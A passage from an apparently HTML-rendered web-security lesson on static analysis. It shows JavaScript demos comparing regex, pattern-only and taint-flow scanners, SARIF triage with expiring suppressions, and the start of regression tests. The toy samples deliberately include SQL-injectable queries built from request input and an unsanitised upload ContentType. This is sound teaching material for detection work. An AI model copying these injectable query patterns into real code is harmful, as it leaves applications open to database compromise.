  return db.query(&#92;&#96;SELECT * FROM books WHERE title LIKE '%&#92;&#36;{q}%'&#92;&#96;);
}
&#96;,
  <span class="tok-comment">// Case 2: Comment + hardcoded constant (Should be CLEAN; naive regex causes False Positive)</span>
  'case2-comment-and-const.js': &#96;
// Legacy note: never write db.query(&#92;&#96;SELECT * FROM users WHERE id = &#92;&#36;{req.query.id}&#92;&#96;)
export function listPublicBooks(db) {
  const tableName = 'books';
  return db.query(&#92;&#96;SELECT id, title FROM &#92;&#36;{tableName} WHERE is_public = 1&#92;&#96;);
}
&#96;,
  <span class="tok-comment">// Case 3: Multi-step single-file taint flow</span>
  <span class="tok-comment">// (Regex &amp; pure pattern-only rules MISS -&gt; FN; taint engines like CodeQL or Semgrep &#96;mode: taint&#96; CATCH)</span>
  'case3-taint-flow.js': &#96;
function normalizeSearch(raw) {
  return raw.trim().toLowerCase();
}
function runRawSearch(db, term) {
  const sql = "SELECT id, title FROM books WHERE title LIKE '%" + term + "%'";
  return db.query(sql);
}
export function handleSearch(req, db) {
  const userInput = req.query.keyword;
  const cleaned = normalizeSearch(userInput);
  return runRawSearch(db, cleaned);
}
&#96;,
  <span class="tok-comment">// Case 4: Sanitized flow via Number.parseInt</span>
  <span class="tok-comment">// (Taint engines with sanitizer/barrier rules clear taint -&gt; TN; pure pattern-only rules cause FP)</span>
  'case4-sanitized-barrier.js': &#96;
export function getBookById(req, db) {
  const rawId = req.query.id;
  const safeId = Number.parseInt(rawId, 10);
  if (!Number.isInteger(safeId)) throw new Error('Invalid id');
  return db.query(&#92;&#96;SELECT id, title FROM books WHERE id = &#92;&#36;{safeId}&#92;&#96;);
}
&#96;,
  <span class="tok-comment">// Case 5: Custom company policy (Semgrep custom rule catches missing safePresignContentType)</span>
  'case5-custom-upload-policy.js': &#96;
export function presignSafe(req, s3) {
  const safeCt = safePresignContentType(req.body.contentType);
  return s3.putObject({ Bucket: 'media', Key: 'u1/a.bin', ContentType: safeCt });
}
export function presignMissingGuard(req, s3) {
  const rawCt = req.body.contentType;
  return s3.putObject({ Bucket: 'media', Key: 'u1/b.html', ContentType: rawCt });
}
&#96;,
};

const GROUND_TRUTH = {
  'case1-direct-sqli.js': { vuln: true, kind: 'SQLi (direct)' },
  'case2-comment-and-const.js': { vuln: false, kind: 'Safe (comment + const)' },
  'case3-taint-flow.js': { vuln: true, kind: 'SQLi (multi-hop taint)' },
  'case4-sanitized-barrier.js': { vuln: false, kind: 'Safe (parseInt barrier)' },
  'case5-custom-upload-policy.js': { vuln: true, kind: 'Custom policy (upload ContentType)' },
};

function stripComments(code) {
  return code.replace(/&#92;/&#92;/.*&#36;/gm, '').replace(/&#92;/&#92;*[&#92;s&#92;S]*?&#92;*&#92;//g, '');
}

<span class="tok-comment">// Level 1: Naive Regex (does not ignore comments, does not know constants or multi-hop flows)</span>
function scanNaiveRegex(code) {
  const hits = [];
  if (/db&#92;.query&#92;s*&#92;(&#92;s*&#96;[^&#96;]*&#92;&#36;&#92;{[^}]+&#92;}[^&#96;]*&#96;/.test(code)) {
    hits.push('REGEX-SQLI: template interpolation inside db.query()');
  }
  return hits;
}

<span class="tok-comment">// Level 2: Pattern-only simulation (models Semgrep &#96;pattern:&#96; rules — NOT &#96;mode: taint&#96;)</span>
<span class="tok-comment">// Ignores comments, recognizes local literal consts, and supports custom org policy patterns.</span>
function scanPatternOnlySim(code) {
  const clean = stripComments(code);
  const hits = [];

  <span class="tok-comment">// Rule A: SQLi pattern excluding literal-only local constants</span>
  const constLiterals = new Set(
    [...clean.matchAll(/const&#92;s+(&#92;w+)&#92;s*=&#92;s*['"][^'"]+['"]&#92;s*;/g)].map((m) =&gt; m[1])
  );
  for (const m of clean.matchAll(/db&#92;.query&#92;s*&#92;(&#92;s*&#96;[^&#96;]*&#92;&#36;&#92;{(&#92;w+)&#92;}[^&#96;]*&#96;/g)) {
    const varName = m[1];
    if (!constLiterals.has(varName)) {
      hits.push(&#96;PATTERN-SQLI: dynamic var "&#36;{varName}" interpolated in db.query()&#96;);
    }
  }

  <span class="tok-comment">// Rule B: Custom company policy (every putObject ContentType must come from safePresignContentType)</span>
  const safeCtVars = new Set(
    [...clean.matchAll(/const&#92;s+(&#92;w+)&#92;s*=&#92;s*safePresignContentType&#92;s*&#92;(/g)].map((m) =&gt; m[1])
  );
  for (const m of clean.matchAll(/putObject&#92;s*&#92;(&#92;s*&#92;{[^}]*ContentType&#92;s*:&#92;s*(&#92;w+)/g)) {
    if (!safeCtVars.has(m[1])) {
      hits.push(&#96;PATTERN-CUSTOM-UPLOAD: ContentType "&#36;{m[1]}" did not pass safePresignContentType()&#96;);
    }
  }
  return hits;
}

<span class="tok-comment">// Level 3: Taint-flow simulation (models CodeQL or Semgrep &#96;mode: taint&#96; with sanitizers/barriers)</span>
function scanTaintFlowSim(code) {
  const clean = stripComments(code);
  const hits = [];
  const tainted = new Map();

  for (const m of clean.matchAll(/const&#92;s+(&#92;w+)&#92;s*=&#92;s*(req&#92;.(?:query|body)&#92;.&#92;w+)&#92;s*;/g)) {
    tainted.set(m[1], [&#96;Source: &#36;{m[2]} -&gt; &#36;{m[1]}&#96;]);
  }

  const SANITIZERS = /&#92;b(?:Number&#92;.parseInt|parseInt|Number|safePresignContentType)&#92;s*&#92;(/;
  const lines = clean.split('&#92;n');
  for (let pass = 0; pass &lt; 3; pass++) {
    for (const line of lines) {
      const assign = line.match(/const&#92;s+(&#92;w+)&#92;s*=&#92;s*([^;]+);/);
      if (!assign) continue;
      const [, lhs, rhs] = assign;
      if (SANITIZERS.test(rhs)) {
        tainted.delete(lhs);
        continue;
      }
      for (const [tv, trace] of tainted.entries()) {
        if (new RegExp(&#96;&#92;&#92;b&#36;{tv}&#92;&#92;b&#96;).test(rhs) &amp;&amp; !tainted.has(lhs)) {
          tainted.set(lhs, [...trace, &#96;Step: &#36;{tv} -&gt; &#36;{lhs} (&#36;{rhs.trim()})&#96;]);
        }
      }
    }

    for (const call of clean.matchAll(/(&#92;w+)&#92;s*&#92;(([^)]+)&#92;)/g)) {
      const [, fnName, argsRaw] = call;
      const args = argsRaw.split(',').map((s) =&gt; s.trim());
      const fnDef = clean.match(new RegExp(&#96;function&#92;&#92;s+&#36;{fnName}&#92;&#92;s*&#92;&#92;(([^)]+)&#92;&#92;)&#96;));
      if (!fnDef) continue;
      const params = fnDef[1].split(',').map((s) =&gt; s.trim());
      args.forEach((arg, idx) =&gt; {
        if (tainted.has(arg) &amp;&amp; params[idx] &amp;&amp; !tainted.has(params[idx])) {
          tainted.set(params[idx], [
            ...tainted.get(arg),
            &#96;Call: &#36;{fnName}(..., &#36;{arg}) -&gt; param &#36;{params[idx]}&#96;,
          ]);
        }
      });
    }
  }

  for (const [tv, trace] of tainted.entries()) {
    const sqliSink = new RegExp(&#96;db&#92;&#92;.query&#92;&#92;s*&#92;&#92;([^)]*&#92;&#92;b&#36;{tv}&#92;&#92;b&#96;);
    if (sqliSink.test(clean)) {
      hits.push({
        rule: 'TAINT-JS-SQLI',
        trace: [...trace, &#96;Sink: db.query(...) consumes tainted "&#36;{tv}"&#96;],
      });
    }
    const uploadSink = new RegExp(&#96;putObject&#92;&#92;s*&#92;&#92;(&#92;&#92;s*&#92;&#92;{[^}]*ContentType&#92;&#92;s*:&#92;&#92;s*&#36;{tv}&#92;&#92;b&#96;);
    if (uploadSink.test(clean)) {
      hits.push({
        rule: 'TAINT-CUSTOM-UPLOAD',
        trace: [...trace, &#96;Sink: putObject({ ContentType: &#36;{tv} }) consumes tainted "&#36;{tv}"&#96;],
      });
    }
  }
  return hits;
}

function classify(flagged, actualVuln) {
  if (flagged &amp;&amp; actualVuln) return 'TP (True Positive)';
  if (flagged &amp;&amp; !actualVuln) return 'FP (False Positive)';
  if (!flagged &amp;&amp; actualVuln) return 'FN (False Negative)';
  return 'TN (True Negative)';
}

const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-10-2-sast-'));
try {
  for (const [name, content] of Object.entries(SAMPLES)) {
    fs.writeFileSync(path.join(tmpDir, name), content, 'utf8');
  }

  const totals = {
    'regex-sim': { TP: 0, FP: 0, FN: 0, TN: 0 },
    'pattern-sim': { TP: 0, FP: 0, FN: 0, TN: 0 },
    'taint-sim': { TP: 0, FP: 0, FN: 0, TN: 0 },
  };

  console.log('=== [SIMULATION] Static Analysis Mechanics: Regex vs Pattern-Only vs Taint-Flow ===');
  console.log('Note: Pure-JS mechanism model (NOT real Semgrep/CodeQL output; TP/FP counts are illustrative).');
  for (const name of Object.keys(SAMPLES)) {
    const code = fs.readFileSync(path.join(tmpDir, name), 'utf8');
    const truth = GROUND_TRUTH[name];

    const rHits = scanNaiveRegex(code);
    const pHits = scanPatternOnlySim(code);
    const tHits = scanTaintFlowSim(code);

    const rRes = classify(rHits.length &gt; 0, truth.vuln);
    const pRes = classify(pHits.length &gt; 0, truth.vuln);
    const tRes = classify(tHits.length &gt; 0, truth.vuln);

    totals['regex-sim'][rRes.slice(0, 2)]++;
    totals['pattern-sim'][pRes.slice(0, 2)]++;
    totals['taint-sim'][tRes.slice(0, 2)]++;

    console.log(&#96;&#92;nFile: &#36;{name} | Ground truth: &#36;{truth.kind}&#96;);
    console.log(&#96;  1. Naive Regex (sim)  : &#36;{rRes}&#36;{rHits.length ? ' -&gt; ' + rHits[0] : ''}&#96;);
    console.log(&#96;  2. Pattern-only (sim) : &#36;{pRes}&#36;{pHits.length ? ' -&gt; ' + pHits[0] : ''}&#96;);
    console.log(&#96;  3. Taint-flow (sim)   : &#36;{tRes}&#36;{tHits.length ? ' -&gt; ' + tHits[0].rule : ''}&#96;);
    if (tHits.length) {
      for (const step of tHits[0].trace) {
        console.log(&#96;       &#36;{step}&#96;);
      }
    }
  }

  console.log('&#92;n=== Illustrative scoreboard across 5 toy cases ===');
  for (const [engine, score] of Object.entries(totals)) {
    console.log(&#96;&#36;{engine.padEnd(12)} | TP=&#36;{score.TP}  FP=&#36;{score.FP}  FN=&#36;{score.FN}  TN=&#36;{score.TN}&#96;);
  }
} finally {
  fs.rmSync(tmpDir, { recursive: true, force: true });
}</code></pre>

<p>Run <code>node chay/sec-10-2-cong-cu/02-ast-pattern-vs-taint-scanner.mjs</code>:</p>
<div class="out">=== [SIMULATION] Static Analysis Mechanics: Regex vs Pattern-Only vs Taint-Flow ===
Note: Pure-JS mechanism model (NOT real Semgrep/CodeQL output; TP/FP counts are illustrative).

File: case1-direct-sqli.js | Ground truth: SQLi (direct)
  1. Naive Regex (sim)  : TP (True Positive) -&gt; REGEX-SQLI: template interpolation inside db.query()
  2. Pattern-only (sim) : TP (True Positive) -&gt; PATTERN-SQLI: dynamic var "q" interpolated in db.query()
  3. Taint-flow (sim)   : TP (True Positive) -&gt; TAINT-JS-SQLI
       Source: req.query.q -&gt; q
       Sink: db.query(...) consumes tainted "q"

File: case2-comment-and-const.js | Ground truth: Safe (comment + const)
  1. Naive Regex (sim)  : FP (False Positive) -&gt; REGEX-SQLI: template interpolation inside db.query()
  2. Pattern-only (sim) : TN (True Negative)
  3. Taint-flow (sim)   : TN (True Negative)

File: case3-taint-flow.js | Ground truth: SQLi (multi-hop taint)
  1. Naive Regex (sim)  : FN (False Negative)
  2. Pattern-only (sim) : FN (False Negative)
  3. Taint-flow (sim)   : TP (True Positive) -&gt; TAINT-JS-SQLI
       Source: req.query.keyword -&gt; userInput
       Step: userInput -&gt; cleaned (normalizeSearch(userInput))
       Call: runRawSearch(..., cleaned) -&gt; param term
       Step: term -&gt; sql ("SELECT id, title FROM books WHERE title LIKE '%" + term + "%'")
       Sink: db.query(...) consumes tainted "sql"

File: case4-sanitized-barrier.js | Ground truth: Safe (parseInt barrier)
  1. Naive Regex (sim)  : FP (False Positive) -&gt; REGEX-SQLI: template interpolation inside db.query()
  2. Pattern-only (sim) : FP (False Positive) -&gt; PATTERN-SQLI: dynamic var "safeId" interpolated in db.query()
  3. Taint-flow (sim)   : TN (True Negative)

File: case5-custom-upload-policy.js | Ground truth: Custom policy (upload ContentType)
  1. Naive Regex (sim)  : FN (False Negative)
  2. Pattern-only (sim) : TP (True Positive) -&gt; PATTERN-CUSTOM-UPLOAD: ContentType "rawCt" did not pass safePresignContentType()
  3. Taint-flow (sim)   : TP (True Positive) -&gt; TAINT-CUSTOM-UPLOAD
       Source: req.body.contentType -&gt; rawCt
       Sink: putObject({ ContentType: rawCt }) consumes tainted "rawCt"

=== Illustrative scoreboard across 5 toy cases ===
regex-sim    | TP=1  FP=2  FN=2  TN=0
pattern-sim  | TP=2  FP=1  FN=1  TN=1
taint-sim    | TP=3  FP=0  FN=0  TN=2</div>

<p>Read that illustrative scoreboard carefully: Naive Regex raised 2 false alarms and missed 2 real bugs; the <strong>pattern-only</strong> simulation (representing pure <code>pattern:</code> matching, not <code>mode: taint</code>) removed comment/constant noise and enforced the custom upload guard, but missed multi-step Case 3 and flagged Case 4; and the <strong>taint-flow</strong> simulation traced <code>req.query.keyword</code> through <code>normalizeSearch</code> and <code>runRawSearch</code> into <code>db.query</code> while recognising <code>Number.parseInt</code> as a barrier so Case 4 stayed clean. Remember: in real tools, <strong>Semgrep OSS</strong> with a <code>mode: taint</code> rule (plus <code>pattern-sanitizers</code> for <code>parseInt</code>) already catches single-file flows like Case 3 and stays quiet on Case 4, while <strong>CodeQL</strong> (and Semgrep Pro) extend that same taint tracking across multiple files.</p>

<h3>5. Reading scanner output and handling false positives without creating blind spots</h3>
<p>Running a scanner is the easy part. The skill that separates a junior who gets buried in noise from an engineer teams rely on is <strong>triage</strong> — classifying every alert into one of four buckets. Think of a kitchen <strong>smoke alarm</strong>:</p>
<table>
<thead>
<tr><th>Outcome</th><th>Smoke alarm analogy</th><th>In security scanning</th><th>What you do</th></tr>
</thead>
<tbody>
<tr><td><strong>True Positive (TP)</strong></td><td>Real fire &rarr; alarm rings</td><td>Real vulnerability accurately flagged</td><td><strong>Fix the root cause</strong> + write a regression test</td></tr>
<tr><td><strong>False Positive (FP)</strong></td><td>Burnt toast &rarr; alarm rings</td><td>Safe code flagged by mistake (e.g., test fixture, validated constant)</td><td>Verify proof, then <strong>suppress narrowly</strong> with rule ID, reason, reviewer, and expiry — or tune the rule</td></tr>
<tr><td><strong>False Negative (FN)</strong></td><td>Real fire &rarr; alarm stays silent</td><td>Real vulnerability the scanner completely missed (scariest!)</td><td>Catch via layered tools (SAST + DAST), custom rules, auth tests, and manual review (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Lesson 10.3</a>)</td></tr>
<tr><td><strong>True Negative (TN)</strong></td><td>Normal kitchen &rarr; silent</td><td>Safe code stays unflagged</td><td>No action needed</td></tr>
</tbody>
</table>

<p>How do teams read alerts from Semgrep, CodeQL, and ZAP in one place instead of juggling three different HTML reports? They standardise on <strong>SARIF 2.1.0</strong> (<em>Static Analysis Results Interchange Format</em>) — an OASIS JSON standard consumed directly by GitHub Code Scanning and VS Code SARIF extensions. <strong>Semgrep</strong> (<code>--sarif</code>) and <strong>CodeQL</strong> emit SARIF 2.1.0 natively; <strong>ZAP</strong> does not output SARIF by default (<code>zap-baseline.py</code> only supports <code>-r</code> HTML, <code>-J</code> JSON, <code>-x</code> XML, and <code>-w</code> Markdown), so teams generate ZAP SARIF via ZAP's <code>sarif-json</code> report add-on (through the Automation Framework) or a converter step. Inside a SARIF file, every finding carries: <code>tool.driver.name</code>, <code>ruleId</code>, <code>level</code> (<code>error</code> / <code>warning</code> / <code>note</code>), <code>locations</code> (file + line), a stable <code>fingerprints</code> hash (so triage decisions survive minor edits), and optional <code>codeFlows</code> (CodeQL's source-to-sink path).</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Read evidence &amp; flow</span><span class="lz-d">Open the SARIF finding: inspect exact file/line, ZAP HTTP evidence, or CodeQL's Source &rarr; Step &rarr; Sink trace.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Verify exploitability</span><span class="lz-d">Ask: can an untrusted caller reach this path in production, or is it dead code, a test fixture, or protected by a sanitiser the tool missed?</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Fix True Positives</span><span class="lz-d">Patch the root cause (never cosmetic tweaks) and add a <code>node:test</code> regression test so it cannot return.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Suppress FPs with guardrails</span><span class="lz-d">Scope suppression to ONE rule + ONE fingerprint/line, with a written justification, reviewer name, and an <strong>expiration date</strong> for re-review.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Tune rules over time</span><span class="lz-d">If the same rule produces repeated FPs across the repo, add your framework sanitiser to the rule config instead of scattering inline ignores.</span></div>
</div>

<div class="callout warn"><strong>Simulation notice — mechanism model, NOT live output from real tools:</strong> Demo 3 uses a hand-crafted, schema-valid <strong>SARIF 2.1.0</strong> fixture representing what a unified triage script receives after gathering native SARIF from CodeQL and Semgrep plus converted SARIF from ZAP (via ZAP's <code>sarif-json</code> add-on or a converter). The findings and counts are <strong>illustrative</strong> so you can practise parsing SARIF and enforcing time-bounded suppressions locally in Node.js.</div>

<p>Demo 3 reads that combined SARIF 2.1.0 JSON report, matches each finding against an audited suppression baseline, flags an <strong>expired suppression</strong> automatically, and prints a clear CI Gate verdict:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-2-cong-cu/03-read-sarif-and-triage.mjs</span>
<span class="tok-comment">// Mechanism simulation using a schema-valid SARIF 2.1.0 fixture combining native SARIF</span>
<span class="tok-comment">// (CodeQL, Semgrep) and converted ZAP SARIF (via ZAP's &#96;sarif-json&#96; add-on / converter),</span>
<span class="tok-comment">// applying a time-bounded false-positive suppression baseline, and computing a CI gate verdict.</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const SARIF_REPORT = {
  version: '2.1.0',
  &#36;schema: 'https://json.schemastore.org/sarif-2.1.0.json',
  runs: [
    {
      tool: { driver: { name: 'CodeQL', version: '2.20.0' } },
      results: [
        {
          ruleId: 'js/sql-injection',
          level: 'error',
          fingerprints: { primaryLocationLineHash: 'fp-sqli-001' },
          message: { text: 'This query depends on a user-provided value from req.query.keyword.' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'src/repositories/books.repo.ts' }, region: { startLine: 18 } } },
          ],
          codeFlows: [
            {
              threadFlows: [
                {
                  locations: [
                    { location: { message: { text: 'Source: req.query.keyword (src/routes/books.routes.ts:12)' } } },
                    { location: { message: { text: 'Step: normalizeSearch(raw) (src/utils/text.ts:5)' } } },
                    { location: { message: { text: 'Sink: db.query(sql) (src/repositories/books.repo.ts:18)' } } },
                  ],
                },
              ],
            },
          ],
        },
        {
          ruleId: 'js/sql-injection',
          level: 'error',
          fingerprints: { primaryLocationLineHash: 'fp-fixture-002' },
          message: { text: 'Dynamic SQL string inside test fixture.' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'test/fixtures/sqli-regression.test.ts' }, region: { startLine: 9 } } },
          ],
        },
      ],
    },
    {
      tool: { driver: { name: 'Semgrep', version: '1.110.0' } },
      results: [
        {
          ruleId: 'org.upload.presign-must-sanitize-content-type',
          level: 'error',
          fingerprints: { primaryLocationLineHash: 'fp-upload-003' },
          message: { text: 'PutObjectCommand ContentType is not wrapped in safePresignContentType().' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'src/routes/hub.routes.ts' }, region: { startLine: 44 } } },
          ],
        },
        {
          ruleId: 'javascript.lang.security.audit.unsafe-formatstring',
          level: 'warning',
          fingerprints: { primaryLocationLineHash: 'fp-log-const-004' },
          message: { text: 'Format string detected in logger call.' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'src/utils/logger.ts' }, region: { startLine: 27 } } },
          ],
        },
      ],
    },
    {
      tool: { driver: { name: 'ZAP', version: '2.16.0' } },
      results: [
        {
          ruleId: '40012-reflected-xss',
          level: 'error',
          fingerprints: { primaryLocationLineHash: 'fp-xss-005' },
          message: { text: 'Reflected XSS detected on /search?q= with unescaped probe tag.' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'http://127.0.0.1:18561/search' }, region: { startLine: 1 } } },
          ],
        },
        {
          ruleId: '10038-csp-missing',
          level: 'warning',
          fingerprints: { primaryLocationLineHash: 'fp-dev-csp-006' },
          message: { text: 'CSP header missing on local Swagger dev route /api-docs.' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'http://127.0.0.1:18561/api-docs' }, region: { startLine: 1 } } },
          ],
        },
      ],
    },
  ],
};

<span class="tok-comment">// Audited false-positive / accepted-risk baseline (must include reason, reviewer, and non-expired date)</span>
const TRIAGE_BASELINE = [
  {
    fingerprint: 'fp-fixture-002',
    status: 'false_positive',
    reason: 'Deliberate vulnerable snippet inside isolated unit-test fixture; never imported in production.',
    reviewer: 'sec-lead',
    expiresAt: '2027-06-01',
  },
  {
    fingerprint: 'fp-log-const-004',
    status: 'false_positive',
    reason: 'First argument is a hardcoded static template constant; user input is passed in separate structured JSON field.',
    reviewer: 'backend-lead',
    expiresAt: '2027-06-01',
  },
  {
    fingerprint: 'fp-dev-csp-006',
    status: 'accepted_risk',
    reason: 'Swagger UI disabled in production (NODE_ENV=production returns 404); dev-only route.',
    reviewer: 'sec-lead',
    expiresAt: '2026-01-15', <span class="tok-comment">// EXPIRED! Gate must flag this for re-review!</span>
  },
];

function evaluateSarif(sarif, baseline, todayIso) {
  const byFp = new Map(baseline.map((b) =&gt; [b.fingerprint, b]));
  const blocking = [];
  const suppressed = [];
  const expiredSuppressions = [];

  for (const run of sarif.runs) {
    const tool = run.tool.driver.name;
    for (const r of run.results) {
      const fp = r.fingerprints?.primaryLocationLineHash || 'unknown';
      const loc = r.locations?.[0]?.physicalLocation;
      const where = &#96;&#36;{loc?.artifactLocation?.uri ?? 'unknown'}:&#36;{loc?.region?.startLine ?? 0}&#96;;
      const entry = byFp.get(fp);

      if (entry) {
        if (!entry.reason || !entry.reviewer || !entry.expiresAt) {
          blocking.push({ tool, ruleId: r.ruleId, level: r.level, where, note: 'INVALID SUPPRESSION (missing reason/reviewer/expiry)' });
        } else if (entry.expiresAt &lt; todayIso) {
          expiredSuppressions.push({ tool, ruleId: r.ruleId, where, expiresAt: entry.expiresAt, reason: entry.reason });
        } else {
          suppressed.push({ tool, ruleId: r.ruleId, where, status: entry.status, reviewer: entry.reviewer, expiresAt: entry.expiresAt });
        }
        continue;
      }

      const flowSteps = r.codeFlows?.[0]?.threadFlows?.[0]?.locations?.map((l) =&gt; l.location.message.text) ?? [];
      blocking.push({ tool, ruleId: r.ruleId, level: r.level, where, message: r.message.text, flowSteps });
    }
  }

  return { blocking, suppressed, expiredSuppressions };
}

const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-10-2-sarif-'));
try {
  const sarifPath = path.join(tmpDir, 'combined.sarif.json');
  fs.writeFileSync(sarifPath, JSON.stringify(SARIF_REPORT, null, 2), 'utf8');
  const parsed = JSON.parse(fs.readFileSync(sarifPath, 'utf8'));

  const TODAY = '2026-12-01';
  const result = evaluateSarif(parsed, TRIAGE_BASELINE, TODAY);

  console.log(&#96;=== SARIF 2.1.0 Triage Report (Reference Date: &#36;{TODAY}) ===&#96;);
  console.log(&#96;&#92;n[1] Actionable Findings (Must Fix): &#36;{result.blocking.length}&#96;);
  for (const b of result.blocking) {
    console.log(&#96;  - [&#36;{b.tool}][&#36;{b.level.toUpperCase()}] &#36;{b.ruleId} @ &#36;{b.where}&#96;);
    console.log(&#96;    Message: &#36;{b.message || b.note}&#96;);
    for (const step of b.flowSteps || []) {
      console.log(&#96;    Flow   : &#36;{step}&#96;);
    }
  }

  console.log(&#96;&#92;n[2] Valid Audited Suppressions (False Positives): &#36;{result.suppressed.length}&#96;);
  for (const s of result.suppressed) {
    console.log(&#96;  - [&#36;{s.tool}] &#36;{s.ruleId} @ &#36;{s.where} (&#36;{s.status}, by &#36;{s.reviewer}, expires &#36;{s.expiresAt})&#96;);
  }

  console.log(&#96;&#92;n[3] Expired Suppressions (Need Re-Review): &#36;{result.expiredSuppressions.length}&#96;);
  for (const e of result.expiredSuppressions) {
    console.log(&#96;  - [&#36;{e.tool}] &#36;{e.ruleId} @ &#36;{e.where} (EXPIRED on &#36;{e.expiresAt})&#96;);
  }

  const highBlocking = result.blocking.filter((b) =&gt; b.level === 'error').length;
  const gatePass = highBlocking === 0 &amp;&amp; result.expiredSuppressions.length === 0;
  console.log(&#96;&#92;nCI Gate Verdict: &#36;{gatePass ? 'PASS' : 'FAIL'} (blocking errors=&#36;{highBlocking}, expired suppressions=&#36;{result.expiredSuppressions.length})&#96;);
} finally {
  fs.rmSync(tmpDir, { recursive: true, force: true });
}</code></pre>

<p>Run <code>node chay/sec-10-2-cong-cu/03-read-sarif-and-triage.mjs</code>:</p>
<div class="out">=== SARIF 2.1.0 Triage Report (Reference Date: 2026-12-01) ===

[1] Actionable Findings (Must Fix): 3
  - [CodeQL][ERROR] js/sql-injection @ src/repositories/books.repo.ts:18
    Message: This query depends on a user-provided value from req.query.keyword.
    Flow   : Source: req.query.keyword (src/routes/books.routes.ts:12)
    Flow   : Step: normalizeSearch(raw) (src/utils/text.ts:5)
    Flow   : Sink: db.query(sql) (src/repositories/books.repo.ts:18)
  - [Semgrep][ERROR] org.upload.presign-must-sanitize-content-type @ src/routes/hub.routes.ts:44
    Message: PutObjectCommand ContentType is not wrapped in safePresignContentType().
  - [ZAP][ERROR] 40012-reflected-xss @ http://127.0.0.1:18561/search:1
    Message: Reflected XSS detected on /search?q= with unescaped probe tag.

[2] Valid Audited Suppressions (False Positives): 2
  - [CodeQL] js/sql-injection @ test/fixtures/sqli-regression.test.ts:9 (false_positive, by sec-lead, expires 2027-06-01)
  - [Semgrep] javascript.lang.security.audit.unsafe-formatstring @ src/utils/logger.ts:27 (false_positive, by backend-lead, expires 2027-06-01)

[3] Expired Suppressions (Need Re-Review): 1
  - [ZAP] 10038-csp-missing @ http://127.0.0.1:18561/api-docs:1 (EXPIRED on 2026-01-15)

CI Gate Verdict: FAIL (blocking errors=3, expired suppressions=1)</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — turning on every scanner rule in blocking mode on day one (Alert Fatigue).</strong> When a team enables hundreds of noisy audit rules and immediately fails PR builds on every warning, developers react by writing bare <code>// nosemgrep</code> comments (which silence <em>every</em> rule on that line, even real future bugs!) or lobbying to turn off scanning altogether. Instead: (1) start with high-confidence rules only (<code>security-audit</code> / high-severity error rules) in blocking mode while running noisy rules in comment-only mode; (2) when suppressing a verified false positive inline, <strong>always</strong> name the exact rule ID and explain why — e.g. <code>// nosemgrep: javascript.lang.security.audit.unsafe-formatstring -- static constant template; user data is in metadata object (reviewed @lead)</code> — and require PR review on every suppression.</p></div>

<h3>6. Locking fixes permanently: turning scanner findings into regression tests</h3>
<p>Finding and fixing a bug once is only half the job. What stops a teammate from accidentally re-introducing the exact same Reflected XSS or SQLi three sprints later? Convert every confirmed scanner finding into a fast, zero-dependency <code>node:test</code> regression gate (<a href="/courses/testing">Testing course</a>). Demo 4 runs four automated assertions covering ZAP Passive, ZAP Active, CodeQL SQLi, and our SARIF suppression policy:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-2-cong-cu/04-scanner-ci-gate.mjs</span>
<span class="tok-comment">// Turns confirmed scanner findings (ZAP + Semgrep + CodeQL) into permanent</span>
<span class="tok-comment">// node:test regression gates so fixed bugs can never silently return.</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';

let server;
let db;
const PORT = 18563;
const BASE = &#96;http://127.0.0.1:&#36;{PORT}&#96;;

function escapeHtml(s) {
  return String(s).replace(/&amp;/g, '&amp;amp;').replace(/&lt;/g, '&amp;lt;').replace(/&gt;/g, '&amp;gt;').replace(/"/g, '&amp;quot;');
}

function validateSuppressionRecord(record, todayIso) {
  if (!record.fingerprint || !record.reason || !record.reviewer || !record.expiresAt) return false;
  if (record.reason.trim().length &lt; 15) return false;
  return record.expiresAt &gt;= todayIso;
}

test.before(async () =&gt; {
  db = new DatabaseSync(':memory:');
  db.exec(&#96;
    CREATE TABLE books (id INTEGER PRIMARY KEY, title TEXT, is_public INTEGER);
    INSERT INTO books VALUES (1, 'Node Security', 1), (2, 'INTERNAL_SECRET_DRAFT', 0);
  &#96;);

  server = http.createServer((req, res) =&gt; {
    const url = new URL(req.url, BASE);
    res.setHeader('Content-Security-Policy', "default-src 'self'; frame-ancestors 'none'");
    res.setHeader('X-Content-Type-Options', 'nosniff');
    res.setHeader('X-Frame-Options', 'DENY');

    if (url.pathname === '/') {
      res.setHeader('Set-Cookie', 'sid=ok; Path=/; HttpOnly; SameSite=Lax');
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('&lt;h1&gt;Hardened Portal&lt;/h1&gt;');
      return;
    }

    if (url.pathname === '/search') {
      const q = url.searchParams.get('q') ?? '';
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end(&#96;&lt;p&gt;Query: &#36;{escapeHtml(q)}&lt;/p&gt;&#96;);
      return;
    }

    if (url.pathname === '/api/books') {
      const title = url.searchParams.get('title') ?? '';
      const rows = db.prepare('SELECT id, title FROM books WHERE is_public = 1 AND title LIKE ?').all(&#96;%&#36;{title}%&#96;);
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ items: rows }));
      return;
    }

    res.writeHead(404).end('Not Found');
  });

  await new Promise((resolve) =&gt; server.listen(PORT, '127.0.0.1', resolve));
});

test.after(async () =&gt; {
  await new Promise((resolve) =&gt; server.close(resolve));
  db.close();
});

